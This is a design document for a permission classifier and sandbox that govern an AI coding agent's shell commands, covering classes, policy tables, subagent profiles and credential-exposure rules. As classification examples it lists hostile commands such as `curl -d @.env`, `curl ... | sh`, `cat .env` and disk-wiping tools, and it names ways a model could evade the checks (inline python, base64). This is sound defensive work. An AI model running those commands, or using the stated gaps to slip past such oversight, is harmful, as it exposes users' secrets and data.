---
title: Automatic permission checks for shell commands
kind: concept
status: active
created: 2026-12-25
updated: 2026-12-28
related: [closed_world_docker_concept.md, local_sandbox_allowlist_concept.md, workspace_containment_concept.md, permission_policy_simplification_concept.md]
---
# Automatic permission checks for shell commands

Status: agreed on 2026-12-25. Phases 1–3, 5, 7, 9 and 10 are complete. Phases 6 and 8 are in progress. Phases 4 and 11 await hands-on review. **Deprecated/superseded parts (2026-12-28):** (1) the allow-read-all host sandbox and shared host `/tmp` are superseded by [local_sandbox_allowlist_concept.md](local_sandbox_allowlist_concept.md); (2) the eval-only container assumption is superseded by [closed_world_docker_concept.md](closed_world_docker_concept.md); (3) unscoped `gh`/`hf` "own login" silent execution is superseded by `scope.yaml` (PR #41); and (4) speculative read-only trials and reactive stderr-scraping retries are deprecated in favor of explicit scope and narrow containment ([permission_policy_simplification_concept.md](permission_policy_simplification_concept.md)). Phases 1 to 5 (classifier, policy and middleware, credentials, request text and "always
allow", local sandbox) are done, and so are the parts of phases 6 to 8 that were built the same day; all of it was merged
into `main` on 2026-12-25 (pull request #1). The sandbox was tested on macOS and on the benchmark host (Linux).
The logins of other tools as credential files (phase 3) and the commands that may use the login of their tool (phase 7) were
merged the same day (pull request #4), and so were the faults found by a comparison with CC Safety Net (phase 1, pull request #9).
Not done: replaying `liberal` traces and the comparison of solve rates (phase 6), which needs an eval suite that runs the
orchestrator; the redaction of `.env` values from output (phase 7); trying commands read-only on Linux (phase 8). Stopping programs that the agent started and npm index queries (phase 8), fixes from two long Python and Java runs (phase 9), and host-specific `curl` and runner path fixes (phase 10) shipped after the first merge. The Linux loopback bridge (phase 11) awaits review on the current sandbox, including older `curl` behavior. The redirect behind a list of commands, `chmod` on credential files (phase 3) and the reason in the title of a request (phase 4)
were merged on 2026-12-26 and 27 (pull requests #14, #16, #19).
The names for "always allow" (phase 4) were changed afterwards (pull request #8).
For phase 4, verify in a live ACP client that switching modes during a turn changes subsequent calls and leaves a pending request intact.
`harness run` now runs in a sandbox, `liberal` by default. The five questions of the first version
are decided (section "Decisions") and the text below is the design with those decisions in it. Added the same day: a liberal
setting for headless runs; and a local sandbox for it (Seatbelt, bubblewrap); headless runs are sandboxed and `liberal` by default (Q6).
Also added: the first `read` table, taken from the shell commands of a recorded session, and the rule for
reads that do not name their files (Q7).

## Problem

Today a mode is a list of tool names that need approval (`MODES` in the orchestrator module): `ask` asks for
every `execute` call, `accept_edits` too, `auto` for none. The decision never looks at the command. So:

- `ask` and `accept_edits` stop for `git status` and `grep -n` as they do for `rm -rf`, which trains the user
  to approve without reading;
- `auto` runs `git reset --hard` and `cat .env` without a word;
- a subagent can only have the shell or not have it. The reproducer and runner planned in `SPEC.md` need
  something between "no shell" and "any command";
- a headless run (eval, `harness run`) has nobody to ask. `harness run` therefore uses `auto` and runs every
  command, on the user's machine, with nothing recorded about what kind of command it was.

## Proposal in short

Parse each command, classify every simple command in it, combine the classes, and let a policy table turn
the result into one of three decisions: **allow**, **ask** the user, or **refuse**. A refusal goes back to
the model as the tool result, with the reason, so it can choose another command. The orchestrator's decision
depends on the session mode and on whether anybody can be asked. A subagent is never asked for: its
decision is allow or refuse, from a fixed profile.

The aim is fewer questions, not more: a question is kept for the cases where the answer matters
(`destructive`, `secret`), and everything that can be decided from the command line is decided without one.

## Classes

A command gets one *effect* and any number of *flags*. Credential exposure is a flag, not a fourth effect,
because it is independent of the effect: `cat .env` reads, `cp .env /tmp/x` writes, and both expose.

| Effect | Meaning | Examples |
|---|---|---|
| `read` | Changes nothing | `grep`, `sed -n`, `ls`, `git status`, `git diff`, `wc`, `find` without an action |
| `write` | An ordinary change inside the workspace, comparable to an edit; also running the project's own code | `sed -i`, `mkdir`, `touch`, `> out.txt`, `git add`, `git commit`, `mv` within the workspace; `pytest`, `make`, `uv run ...` |
| `destructive` | Loses work, or is hard to undo | `rm -r`, `git reset --hard`, `git clean -f`, `git push --force`, `find -delete`, `truncate`, any write outside the workspace and outside `/tmp` |
| `unknown` | The classifier cannot tell | a command not in the tables, a command name from a variable, a parse error, `python -c '...'` |

| Flag | Meaning | Examples |
|---|---|---|
| `secret` | Content of a credential file, or of a credential variable, can reach the model or leave the machine | `cat .env`, `printenv`, `echo $OPENROUTER_API_KEY`, `curl -d @.env` |

`unknown` is a result of its own and never silently becomes `read` or `write`.

**Runners.** Commands that run code of the project (`pytest`, `uv run ...`, `make`, `npm test`,
`python FILE` with a file inside the workspace) are in a table of their own and are `write`: the code they
run is in the workspace, which the agent may edit in the same mode, so running it asks for no more trust
than editing it. A program not in the runner table stays `unknown`, and so does code given inline
(`python -c`, `node -e`).

## Parsing and classification

**Parser.** The `bash` grammar of `ast-grep-py`, which is already a dependency. Checked on 0.51.4: pipelines,
lists, redirects, command substitution, variable assignments and `if` blocks come out as separate nodes, and
an unterminated quote gives an `ERROR` node. No new dependency, and no hand-written tokenizer.

**Per simple command.** A table keyed by command name gives the effect; an entry may depend on arguments:

- options that change the effect: `sed -n` is `read`, `sed -i` is `write`; `find` is `read`, with `-delete`
  `destructive`, with `-exec` the class of the command behind it;
- subcommands: `git status|diff|log|show` `read`; `git add|commit|stash|switch` `write`;
  `git reset --hard`, `git clean -f`, `git checkout -- PATH`, `git push --force`, `git branch -D` `destructive`;
- wrappers, which take the class of what they wrap: `env`, `time`, `timeout`, `nohup`, `xargs`, `sudo` (plus
  always at least `ask`);
- an inner command line given as a literal string is parsed recursively (`bash -c '...'`, `sh -c`); given any
  other way it is `unknown` (`eval "$X"`, `bash script.sh`, `curl ... | sh`).

**Redirects.** `> FILE` and `>> FILE` make the statement at least `write`; to `/dev/null` or a file
descriptor they change nothing; `>` on an existing tracked file is still `write` (git can restore it).

**Paths.** A path argument that is literal is resolved against the working directory. A write or delete
target outside the workspace raises the effect to `destructive`. The exception is a temporary directory
(`/tmp`, `/private/tmp`, listed in the tables), taken to hold only state that may disappear with the agent
session: a write below it keeps its class, so `cat > /tmp/check.ts` is `write`, and a delete whose targets
are all below it is `write` too (`rm /tmp/check.ts`). `rm notes.md /tmp/check.ts` and `rm -rf /tmp` itself
stay `destructive`. For a subagent's `scratch` profile a temporary file is not inside its workspace. A target that is not literal (`"$DIR"/build`,
a glob that can leave the workspace) raises a `write` command to `unknown`, since it cannot be shown to stay
inside; a `destructive` command stays `destructive`.

**Combining.** The class of a pipeline, list, subshell, substitution or block is the strictest effect among
its parts (`read` < `write` < `unknown` < `destructive`) and the union of their flags. The result keeps, for
each part, its text, effect, flags and the rule that decided, so the request shown to the user and the
refusal shown to the model can name the part: "`rm -rf build` is destructive", not "the command is
destructive".

**Anything else** — a parse error, a construct the walker does not handle (functions, `trap`, process
substitution until it is covered) — is `unknown`. The walker lists the node kinds it understands; an
unlisted kind is `unknown`, so a grammar update cannot widen what is allowed.

## First `read` table, from a trace

Source: session `962d851e` (2026-12-25, `a web application`, orchestrator in mode `ask`, task: an overview
of the project and what could be improved). It has 36 `execute` calls with 263 simple
commands. The `bash` grammar parsed all 36 without an `ERROR` node. Every call was a question to the user, and every one was approved.

With the table below, 22 of the 36 calls are `read` as a whole and need no question in any mode; 228 of the
263 simple commands are in the table. What the other 14 calls contain is listed under "Not in the table".

### Commands

"Trace" is the number of occurrences and, in brackets, of calls. Commands without a number did not occur and
are included because they are as common in exploring. An entry is `read` unless one of the listed
exceptions applies; each exception needs a line in the corpus of phase 1. An option that writes a file
(`sort -o`) makes the command `unknown`, not `write`: the classifier does not resolve the option's target.

| Command | Trace | `read` with | Exceptions |
|---|---|---|---|
| `echo`, `printf` | 82 (27) | any arguments; mostly separators (`echo "=== lint ==="`) | a credential variable in the arguments sets `secret` |
| `cd` | 33 (33) | a literal directory; it changes the directory that later paths of the same command line are resolved against | a directory that is not literal: later path arguments count as not literal |
| `grep`, `rg` | 31 (12) | `-r -n -l -c -o -v -i -E -F -w -A -B -C`, `--include`, `--exclude`, `--exclude-dir` | `rg --pre` runs a program: `unknown` |
| `head`, `tail` | 32 (23) | `-N`, `-n N`, `-c N` | — |
| `cat` | 14 (11) | any files | — |
| `find` | 8 (7) | tests and `-print`, `-prune`, `-maxdepth`, `-not`, `-o` | `-delete` `destructive`; `-exec`, `-execdir`, `-ok` the class of the command behind it; `-fprint`, `-fls` `unknown` |
| `ls` | 8 (4) | any options | — |
| `sort` | 6 (5) | `-r -n -u -k -t` | `-o FILE` `unknown` |
| `git log`, `git status`, `git diff` | 6 (4) | `--oneline`, `--short`, `--stat`, `-N`, paths | `--output=FILE` `unknown`; the global options `-c` and `--exec-path` `unknown` |
| `git show`, `git blame`, `git ls-files`, `git rev-parse`, `git grep`, `git branch` without a name, `git remote -v`, `git stash list` | — | | as above; `git grep -O` `unknown` |
| `wc` | 3 (3) | `-l -w -c` | — |
| `sed` | 2 (2) | `-n` with `p`; a substitution printed to standard output | `-i` `write`; a script with the commands `w` or `e` `unknown` |
| `which`, `command -v`, `type` | 1 (1) | | — |
| `du`, `df` | 1 (1) | | — |
| `tr`, `cut`, `uniq`, `nl`, `column` | 1 (1) | | `uniq IN OUT` `unknown` |
| `pwd`, `basename`, `dirname`, `realpath`, `stat`, `file`, `tree`, `date` | — | | `tree -o FILE` `unknown`; `date -s` `unknown` |
| `diff`, `cmp`, `comm` | — | | — |
| `test`, `[`, `true`, `false` | — | | — |
| `awk` | — | a literal program | a program containing `system`, `getline`, `|` or `>`: `unknown` |
| `jq` | — | a literal filter | — |

Not `read`, although they only print: `env`, `printenv`, `set` and `export -p` carry the flag `secret`
(section "Credential exposure"). `tee` is `write`. `less` and `more` wait for a terminal and stay `unknown`.

### Combinations

All of these occurred, and the class of each follows from the rule "Combining"; the walker has to
understand these node kinds for the 22 calls to come out `read`.

| Form | Calls | Example from the trace | Class |
|---|---|---|---|
| `cd DIR && ...` | 33 | `cd /home/me/app && find src -type f \| sort` | that of the rest; paths resolved against `DIR` |
| lists with `&&`, `;`, `\|\|` | 33 | `grep -rn "onKeyDown" src \|\| echo "NONE"` | strictest part |
| pipeline into `head`, `tail`, `sort`, `wc`, `grep` | 26 | `grep -rn "@ui" src --include=*.tsx \| head` (`grep \| head` 11 times, `find \| sort` 5, `grep \| grep` 3) | strictest part |
| `2>/dev/null`, `2>&1` | 20 | `ls -la data output exports 2>/dev/null` | unchanged |
| `for` over literal words | 4 | `for f in src/app/a/page.tsx src/app/b/\[slug\]/page.tsx; do echo "=== $f ==="; cat "$f"; done` | that of the body, once for each word put in the variable's place |
| assignment from a substitution | 2 | `n=$(grep -rl "$d" src scripts 2>/dev/null \| wc -l \| tr -d ' ')` | that of the substitution |
| glob in a read argument | 1 | `wc -l src/lib/**/*.ts scripts/* \| sort -rn \| head -50` | `read`, unless it matches a credential source (Q7) |

Two additions to "Parsing and classification" come out of this:

- **`cd`.** 33 of 36 calls start with `cd` to the workspace, one goes to a subdirectory (`cd .../tools`).
  The walker keeps a current directory while it goes through a list and resolves paths against it. Without
  this, every relative path after a `cd` is resolved against the wrong directory.
- **`for` over literal words.** The loop variable takes each word in turn and the body is classified once
  per word. `cat "$f"` then has a literal path, and the credential rule sees it. A loop over anything else
  (`$(...)`, a glob, `"$@"`) leaves the variable not literal.

### Not in the table

Seen in the trace and deliberately left out. They stay what the rules make them.

| What | Calls | Class | Remark |
|---|---|---|---|
| `node -e '...'` | 9 | `unknown` | Inline code. Five queried the database, two tested a JavaScript function, one inserted a session row and one deleted it again; the command line shows none of this |
| `npm run lint`, `npm run build`, `npx tsc --noEmit`, `npx eslint` | 4 | `write` | Candidates for the runner table; `npx` with a package that is not installed downloads it, so the entry names the tools |
| `export PATH="$HOME/...:$PATH"` | 12 | `unknown` for what follows | An assignment to `PATH` changes what every later name means. The model needed it because `node` was not on the shell's `PATH` (calls 6 and 7 went into finding it). To be solved in the shell's environment, not in the table |
| `(npx next dev -p 3999 > /tmp/dev.log 2>&1 &)`, `sleep 25` | 1 | `unknown` | A server in the background |
| `curl -s http://localhost:3999/...` | 2 | `unknown` | Network, and `-o /tmp/out.json` writes outside the workspace |
| `pkill -f "next dev -p 3999"` | 1 | `unknown` | Stops processes by pattern |
| `> /tmp/cookie.txt`, `> /tmp/dev.log` | 2 | `write` | At first `destructive`, as a write outside the workspace. Decided 2026-12-25: a write below `/tmp` is an ordinary write (section "Paths") |

One call in the trace confirms the mask rule: `sed 's/=.*/=<redacted>/' .env` is the form the refusal text
recommends, and the model chose it on its own.

## Credential exposure

The `secret` flag is set when a command reads a credential source and the content is not masked before it
reaches standard output, a file outside the workspace, or the network.

- **Sources.** Files matching a list in the bundle (first version: `.env`, `.env.*` except `.env.example`,
  `*.pem`, `*.key`, `id_rsa*`, `id_ed25519*`, `.netrc`, `.npmrc`, `.pypirc`, `~/.aws/credentials`,
  `~/.config/agent-harness/env`; the logins of other tools were added later, see phase 3); the whole environment (`env`, `printenv`, `set`, `export -p`); a variable
  whose name matches `*KEY*`, `*TOKEN*`, `*SECRET*`, `*PASSWORD*`.
- **Masks.** A pipeline stage after the source clears the flag if it cannot pass a value on: `wc`,
  `grep -c`, `grep -q`, `grep -l`, `cut -d= -f1`, `awk -F= '{print $1}'`, and a `sed` substitution whose
  pattern consumes everything after the `=` (`s/=.*/=xxx/`). The same options given to the command itself
  count (`grep -c TOKEN .env`, `sed 's/=.*/=xxx/' .env`). `grep -v` is not a mask: whether it removes every
  line with a secret depends on the file, not on the command (`grep -v '^#' .env` prints all of them). The
  refusal text names `cut -d= -f1` and the `sed` form.
- **Sinks that do not expose.** `test -f .env`, `ls -l .env`, `[ -s .env ]`, `source .env` and `. .env`
  (the values enter the shell, not the output; what runs next is classified on its own).

**Reads that do not name their files** (Q7). The caller gives `classify()` the list of credential sources
that exist in the workspace, found once per session. A recursive read of a directory that contains one
(`grep -rn KEY .`), or a glob that matches one (`cat .e*`), sets `secret` unless the command excludes the
file (`--exclude`) or masks its output (`-l`, `-c`). The refusal names the file and the `--exclude` to add.
A `for` variable over literal words is resolved by the walker. Any other path that is not literal
(`cat "$f"`) stays `read`; see "Limits".

Two things outside the shell belong to the same rule, otherwise the model reads the file another way:

- `read_file`, `grep` and `read_span` on a credential source get the same decision as `cat` on it;
- the shell is started with the agent's whole environment (`inherit_env=True`), so the provider keys are in
  it. The keys the harness itself needs should not be passed to the shell at all; that removes the most
  likely leak without any classification.

This is a guard against accidents and careless commands. It does not stop a model that sets out to hide
what it does (`python -c`, base64, a script it wrote itself); see "Limits".

## Policy

### Orchestrator

| Class | `ask` | `accept_edits` | `auto` | headless `strict` | headless `liberal` |
|---|---|---|---|---|---|
| `read` | allow | allow | allow | allow | allow |
| `write` | ask | allow | allow | allow | allow |
| `unknown` | ask | ask | allow | refuse | allow, recorded |
| `destructive` | ask | ask | ask | refuse | allow, recorded |
| flag `secret` | ask | ask | ask | refuse | refuse |
| flag `git_config` (hooks or configuration of a repository) | ask | ask | ask | refuse | refuse |

`auto` means "no question for ordinary work"; `destructive` and `secret` are still asked there. The two
headless columns apply to `harness run`, to eval, and to a client that cannot show a request.

### Headless runs: `strict` and `liberal`

A run without a user cannot ask, so it has a setting instead of a mode (`--permissions strict|liberal`).
The default is `liberal` in a sandbox; without a sandbox only `strict` is available (`--no-sandbox`).

- **`strict`** refuses what an interactive session would ask for. It is the setting for a run on the user's
  own files.
- **`liberal`** is for a run inside a sandbox (bubblewrap or a container): the sandbox is what protects the
  machine, so the classifier does not have to. Commands it cannot classify run anyway and are *recorded*:
  the `permission` event carries the command, the part that was `unknown`, and the marker `unclassified`.
  `destructive` commands are allowed and recorded in the same way, since a benchmark task may require them
  and the sandbox bounds the loss. `secret` is still refused: a sandbox does not stop a value from reaching
  the model, and the provider keys are not in the sandbox in the first place.

Why `liberal` exists: whether restricting an agent to commands the tables know costs task performance is
not known, and the tables start small. Refusing in a benchmark would measure the tables, not the agent.
Under `liberal` the agent is not held back, and the record answers the question afterwards:

- the `unclassified` commands of a set of runs, by frequency, are the list of table entries worth adding;
- replaying the classifier over those traces says what share of commands, and of tasks, a `strict` run
  would have refused somewhere;
- the same tasks run under `strict` and `liberal` give the difference in solve rate directly.

The setting is part of the run's stamp (`meta.json`, eval `scores.json`), like the policy hash, so that
results under different settings are not compared by accident. Subagent profiles do not change with it,
except that a `scratch` profile under `liberal` also runs and records `unknown` commands.

### Subagents

A subagent never produces a question. The user approved a delegation, not a dialogue with each helper, and
the definition has to hold where no question can be shown (headless runs, parallel subagents, clients
without child sessions). So every subagent has exactly one shell profile, and the decision is allow or
refuse, the same in every mode:

| Profile | Allowed | Refused |
|---|---|---|
| `none` | no `execute` tool at all | — |
| `read` | `read` | everything else |
| `files` | in a sandbox: `read`; what writes or is `unknown`, where only the files of the task can be written (`worker_subagent_concept.md`) | `destructive`, remote, flagged; without a sandbox everything but `read` |
| `scratch` | `read`; `write` and runners; `destructive` whose targets are all literal paths inside the scratch workspace (`rm -rf build`) | `unknown`; anything touching a path outside the scratch workspace; git commands that rewrite history or contact a remote |

- The flag `secret` is refused in every profile.
- `scratch` exists only for a subagent whose workspace is a `ScratchWorkspace` (X3): a copy, where a deleted
  file loses nothing. A subagent working in the user's workspace gets `none` or `read`.
- A subagent without an entry in the policy gets `none`. The explorer stays `none`.
- The orchestrator is the only agent that changes the user's workspace through the shell, as it is the only
  one that applies edits (`SPEC.md` 5.1).

If a refusal turns out to block real work, the answer is a table entry or a wider profile for that subagent,
decided once, not a question at run time.

### Refusals, requests, trace

- **A refusal** is a tool result with error status: the part that was refused, its class, the rule, and what
  would be accepted ("`cat .env` exposes credentials; to see which keys are set use
  `cut -d= -f1 .env`"). It counts for the loop guard like any other failed call.
- **A request** to the user shows the whole command with the deciding part marked and its class, and offers
  "always allow" only for `write` and `unknown`, keyed by command name and subcommand (`cargo build`,
  `git commit`), never for `destructive` or `secret`. This is the form of "allow-always keyed by tool and
  normalized argument" that `SPEC.md` section 6 asks for.
- Every decision is a `permission` trace event (already an event type in `SPEC.md` T2): command, parts with
  class and rule, decision, and who decided (policy or user).

### Where the policy lives

Outside the bundle, all of it: the command and runner tables, the credential sources and masks, the
orchestrator table and the subagent profiles. The bundle is what the `improve` loop edits, and the policy is
the limit on what any agent, the proposer included, may do; a limit is not a parameter to optimize. The
command tables are policy too, not neutral knowledge: one `read` entry is a silent allow.

- The policy is package data of `agent_harness.permissions` (YAML files next to the classifier), changed by
  a commit like any code. `subagent.yaml` does not carry a shell setting; the profile of a subagent is looked
  up by its name in the policy.
- A user file `~/.config/agent-harness/permissions.yaml` may add table entries and change the orchestrator
  table for that user's interactive sessions. It cannot change subagent profiles, and eval runs ignore it so
  that results stay comparable.
- The policy files themselves, in the package and in the user's config directory, are protected paths: a
  write to them through the shell or the file tools is always asked for the orchestrator and refused for a
  subagent, in every mode. Otherwise an agent working on this repository could change its own limits.
- Since the bundle hash no longer says which policy a run had, `meta.json` of a trace records the policy
  hash next to it.
- The improve loop still helps, as a reader: the measurement of phase 6 lists the commands that came out
  `unknown` or were refused, by frequency, as a suggestion for a person to add entries.

## Sandbox for local runs

> **Deprecated assumptions (2026-12-28):** The two assumptions below—that containers are only for remote eval, and that the local sandbox allows reading *everything* except a credential denylist—are superseded by [closed_world_docker_concept.md](closed_world_docker_concept.md) (closed-world local devcontainers and Compose stacks) and [local_sandbox_allowlist_concept.md](local_sandbox_allowlist_concept.md) (explicit read allowlist on both MacOS and Linux, private `/tmp`, and missing-tool escalation). Likewise, approved commands no longer silently leave the sandbox ([workspace_containment_concept.md](workspace_containment_concept.md), PR #38 and PR #41).

`liberal` needs a sandbox, and a container is too heavy for `harness run` on a checkout. The operating
system's own process sandbox is enough: it is applied per command, needs no image and no root.

| Platform | Mechanism | State |
|---|---|---|
| macOS | Seatbelt, through `/usr/bin/sandbox-exec` with a generated profile | Tried on macOS 27.3.1 on 2026-12-25: writes limited to one directory, `.env` unreadable, network off, ordinary commands work. Apple marks the tool as deprecated; it is still shipped, and other coding agents and browsers rely on it |
| Linux | bubblewrap (`bwrap`): the file system is rebuilt from bind mounts, read-only except the workspace, with a new network namespace | Tried on Ubuntu 26.04 (bubblewrap 0.11.1, kernel 7.0) on 2026-12-25, with the distribution's AppArmor restriction of user namespaces on. Needs unprivileged user namespaces, which some distributions restrict and which are usually not available inside a Docker container |
| Linux, where `bwrap` cannot run | Landlock for files plus seccomp for the network: a rule set the process puts on itself, the nearest thing to Seatbelt in kind. Needs kernel 5.13 or later, and a small helper, since there is no standard command for it | Not tried; only built if the benchmark host turns out not to allow `bwrap` |
| inside the eval container | none of its own: the container is the sandbox | — |

One description of the limits, translated to each mechanism:

- **write**: the workspace (for a subagent with the `scratch` profile, its scratch copy), a temporary
  directory per run, `/dev/null`. Nothing else. `.git` of the user's workspace is writable in the
  orchestrator's sandbox except for its hooks and configuration, not in a subagent's.
- **read**: everything except the credential sources of section "Credential exposure" and the policy files.
  This turns the file part of the `secret` rule from a reading of the command line into something the
  system enforces: `python -c "print(open('.env').read())"` fails like `cat .env` does.
- **network**: off by default, on by a flag of the run (`--network`), recorded in the stamp. Model calls are
  made by the harness process, outside the sandbox, so the agent keeps working with the network off. What a
  task needs from the network (package installs) is the reason for the flag.
- **environment**: the provider keys are not passed in (phase 3).

Classifier and sandbox do different jobs and both stay. The sandbox bounds what a command can do, whatever
it is; the classifier decides whether to ask, tells the model why something is refused, and produces the
record. In an interactive session on the user's own files the sandbox is a second line under the table of
"Policy": a `read` entry that is wrong can no longer write. A command that the user approved and that needs
to leave the sandbox (`git push`, an install) runs outside it; that is what the approval is for.

A `SandboxedShellBackend` wraps the local shell backend: it builds the profile or the `bwrap` arguments
from the description above and reports `sandboxed = True`, which is what `liberal` checks.

## Where it runs

A middleware of ours on `wrap_tool_call`, placed on every agent that has `execute`: it classifies, then
passes the call on or returns the refusal, and writes the `permission` event. The question to the user is
left to the stock approval middleware, whose per-tool config takes a condition on the call (`when`) and a
description (langchain 1.7.1; the first version of this text said it had none). It asks once per model
turn for all calls that need it, in the form the ACP layer already turns into permission requests. An
interrupt of our own per tool call would give several pending interrupts for one turn with parallel calls,
which the ACP layer answers with a single list.

The classifier is a pure function `classify(command, cwd, config) -> Classification` with no dependency on
the agent runtime, so it can be tested from a table and run over recorded traces.

## Limits

- It is not a sandbox. A command that runs code (`pytest`, `make`, `python x.py`) can do anything that code
  does; the class says what the command line shows, not what happens. Isolation stays the job of the scratch
  workspace (X3) and the container backend (R3).
- Tables are never complete. The cost of a gap is an `unknown`, that is an extra question or a refusal, not
  a silent allow; except in `auto` and `liberal`, which run what is `unknown`, in the sandbox if there is one. The cost of a wrong `read` entry is a silent allow, so entries are added with a test.
- Aliases, shell functions and a changed `PATH` in the user's environment are not seen.
- What a command changes counts by where its path leads through symbolic links when it is checked. A link that
  a program or script makes and uses, or that comes with a copied or unpacked directory in the same line, is
  not seen; the sandbox is what stops the rest. `ln` to a place outside is `destructive`.
- The credential rule sees file names and variable names, not content. A token in `config.yaml` is not found.
- A read through a path the classifier cannot resolve (`cat "$f"` with `f` from a substitution) is `read`
  even if the file is a credential source. Only the sandbox stops it.

## Decisions

Questions of the first version, decided by the user on 2026-12-25; Q6 and Q7 came up later the same day.

### Q1: Commands that run project code [done]

Known runners are `write`; everything else stays `unknown` (section "Classes").

### Q2: `destructive` in `auto` mode [done]

Asked in every mode (section "Policy").

### Q3: Is `grep -v` a mask [done]

No (section "Credential exposure").

### Q4: Where the policy lives [done]

Not in the bundle and not editable by the improve loop. The first version proposed the command tables in
the bundle and only the decision table behind a floor in code; the decision is to keep all of it out, since
the tables decide what is allowed as much as the decision table does (section "Where the policy lives").

### Q5: Subagents [done]

A stricter definition that assumes no question can be shown: fixed profiles, allow or refuse (section
"Subagents"). Built in phase 2 with the rest of the policy, not postponed to the first subagent with a shell.

### Q6: Headless default and what happens without a sandbox [done]

Decided 2026-12-25: `harness run` and eval always use a sandboxed backend and default to `liberal`. Where no
sandbox can be set up (no `bwrap`, no user namespaces), the run stops with a message; `--no-sandbox`
continues without one, switches to `strict`, and is written into the run's stamp. `liberal` without a
sandbox is not offered.

### Q7: Reads that do not name their files [done]

Decided 2026-12-25: as proposed below (section "Credential exposure", phase 3).

The credential rule looks at file names on the command line. Three forms in the table above read files
that are not named there: a recursive search (`grep -rn KEY .` prints the matching lines of `.env`), a glob
(`cat .e*`), and a variable (`cat "$f"`). In the trace none of them reached a credential source: all eleven
recursive searches named `src`, `scripts` or a directory below them.

Proposed:

- `for` over literal words is resolved by the walker (above), so nothing is open there;
- the caller gives `classify()` the list of credential sources that exist in the workspace, found once per
  session. A recursive read of a directory that contains one, or a glob that matches one, sets `secret`
  unless the command excludes it (`--exclude`) or masks its output (`-l`, `-c`). `classify()` stays a pure
  function, and the refusal can name the file and the `--exclude` to add;
- any other path that is not literal stays `read`, and "Limits" says so. In a sandbox the file cannot be
  read anyway.

The alternative is to leave all three to the sandbox and to "Limits". That is less to build, and
`grep -rn TOKEN .` in an interactive session without a sandbox then prints the key.

### Questions from a subagent over ACP child sessions [parked]

`SPEC.md` A1 routes a subagent's permission request on its child session, for clients that advertise
`clientCapabilities.subagents`. If that works in practice, a profile could ask for single cases instead of
refusing. Not pursued now: the aim is fewer questions, and the profiles have to hold without it anyway. To
look at again when child sessions exist (WP7) and the trace shows refusals that a question would have solved.

## Phases

### Phase 1: classifier [done]

- [x] `classify()` over the ast-grep bash tree: simple commands, pipelines, lists, subshells, substitutions,
  redirects, wrappers, recursive `-c` strings
- [x] command tables for coreutils, text tools, `git`, `find`, `xargs`, and the runner table; the `read`
  entries and their exceptions as in "First `read` table"
- [x] path resolution against the workspace; non-literal targets
- [x] current directory across a list (`cd DIR && ...`); `for` over literal words
- [x] a corpus of commands with expected class and deciding part, one line each, including the hostile
  cases (quoting tricks, `$(...)` in a command name, `;` inside strings, here-documents)
- [x] the 36 commands of session `962d851e` in the corpus, with the classes given in "First `read` table":
  22 `read`, and calls 25, 26 and 31 as the cases with a server, `curl` and `pkill`

As built (2026-12-25): `src/agent_harness/permissions/` with `classifier.py` and the tables in
`commands.yaml`; `tests/test_permissions_classifier.py` with `tests/fixtures/shell_corpus.tsv` (about 300
commands) and `tests/fixtures/shell_trace_962d851e.jsonl`. The session comes out as 22 `read`, 1 `write`,
11 `unknown`, 2 `destructive` (since the change for `/tmp` below: 13 `unknown`, none `destructive`). A test fails if a `read` entry has no corpus line. Not connected to any
agent. Where it differs from the text above, or decides what the text left open:

- **Unfinished input.** The grammar gives an `ERROR` node for an unterminated quote, but none for
  `echo $(ls` or `(ls`. The classifier checks the closing of each construct itself.
- **Backticks in a here-document** are not parsed by the grammar, and the shell runs them. The classifier
  parses them itself unless the delimiter is quoted.
- **`cd`.** A `cd` can fail, and inside a pipeline it runs in a subshell, which the grammar does not show
  reliably. So the classifier keeps a set of possible directories: exact after `cd DIR &&`, both the old
  and the new one after `cd DIR;`, and a target counts as inside only if it is inside from each.
  `cd sub; rm -rf ../build` is therefore reported as not confined, `cd sub && rm -rf ../build` as confined.
- **Each part says whether its targets stay inside** (`Part.confined`), which the `scratch` profile of
  phase 2 needs.
- **Stricter than the examples:** `rm` is `destructive` without `-r` too. `git checkout` is `destructive`
  except with `-b`, because `git checkout NAME` restores a file as readily as it changes branch;
  `git switch` is `write`. `git commit --amend`, `git rebase`, `git restore` are `destructive`. `git push`
  without force is `unknown`, like `fetch` and `pull`.
- **`sudo`** is `destructive` whatever it wraps, which is the "at least ask" of the text in every mode.
- **`uv run`** is a wrapper, not a runner: `uv run pytest` is `write`, `uv run python -c '...'` stays
  `unknown`, `uv run rm -rf build` `destructive`. A wrapped name that is not in the tables is taken as an
  entry point of the project and is `write`.
- **Variables that change what names mean** (`PATH`, `CDPATH`, `IFS`, `LD_*`, `GIT_*`, `PAGER` and others,
  listed in the tables): setting one makes everything after it `unknown`. The same holds after a function
  definition, `alias`, `eval`, `source`, `trap`. The body of a function and a literal `eval` string are
  classified as well, so `f() { rm -rf build; }; f` is `destructive`.
- **An argument that may hide an option** (`find $ARGS`, `sort *`) makes a command with exceptions
  `unknown`.
- **A command given by path** is looked up only in the standard directories (`/bin/ls`); `./grep` is
  `unknown`. Since 2026-12-26 also a runner without subcommands in the tool directories of the project (`tool_dirs`):
  `./node_modules/.bin/tsc` is what `npx tsc` runs, so it is the same `write`, and it is named `tsc`. Programs there that are
  not such runners stay `unknown`, `npm` too, since `npm ci` gets the network by its name. Waits for review.
- **The flag `secret`** came with phase 3. Until then `env`, `printenv`, `set` without arguments and
  `export -p` were `unknown`, so that nothing that prints the environment was `read` in the meantime.

Compared with CC Safety Net (2026-12-25, <https://github.com/kenryu42/cc-safety-net>). It blocks what is on a list and lets
everything else run, has no classes and no sandbox, so it cannot replace this. Its test cases showed faults here, which the
user asked to have fixed:

- [x] **Long options by their first letters.** `git reset --har` was a `write`, `sort --outp=f` a `read`. Now an
  option counts if it is the beginning of a listed one. The same for the options of `grep` that decide what it reads, and
  for `env -S'...'`, which starts a program.
- [x] **Commands that the grammar does not show** (`shell_text.py`). A backtick in `${x:-...}`, `$(...)` in the
  body of `<<-`, escapes inside backticks, a line continuation inside a word, and a here-document that seems to end
  earlier than it does. All were `read`, in every mode. Now the text is searched for what the tree lacks. A test
  lets bash run about 500 variants with a harmless command, and none that runs may be a `read` or `write`.
- [x] **Known destroyers** are `destructive`, so `auto` asks: `dd` to a target outside the workspace, `mkfs`, `mke2fs`,
  `newfs`, `shred`, and what deletes in `diskutil`, `wipefs`, `sgdisk`, `parted`, `rsync`, `git worktree remove --force`, `git gc --prune`,
  `git reflog expire`, `git filter-branch`. Their other uses stay `unknown`.
- [x] **More credential files:** `*.p12`, `*.pfx`, `*.jks`, `*.keystore`, `*.kdbx`, files named `credentials`, and the logins of
  Gemini CLI, Cursor and Copilot CLI. The sandbox hides them too, so tests that read such a file from the project are asked for.
